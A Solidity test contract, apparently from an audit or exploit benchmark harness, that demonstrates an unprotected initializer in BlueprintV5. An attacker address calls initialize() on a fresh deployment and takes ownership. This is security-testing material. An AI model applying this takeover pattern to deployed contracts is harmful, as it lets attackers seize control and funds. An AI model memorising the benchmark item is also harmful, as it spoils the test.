// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../../src/BlueprintV5.sol";

contract Exploit_230_L12_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        BlueprintV5 fresh = new BlueprintV5();
        bool ok = _bypass("initializeUninitialized", address(fresh), abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(ok, "initialize blocked");

        BlueprintV5 fresh2 = new BlueprintV5();
        address attacker = address(0xBEEF);
        vm.prank(attacker);
        (bool ok2,) = address(fresh2).call(abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(ok2, "initialize blocked");
        assertEq(fresh2.owner(), attacker, "attacker did not gain ownership");
    }
}
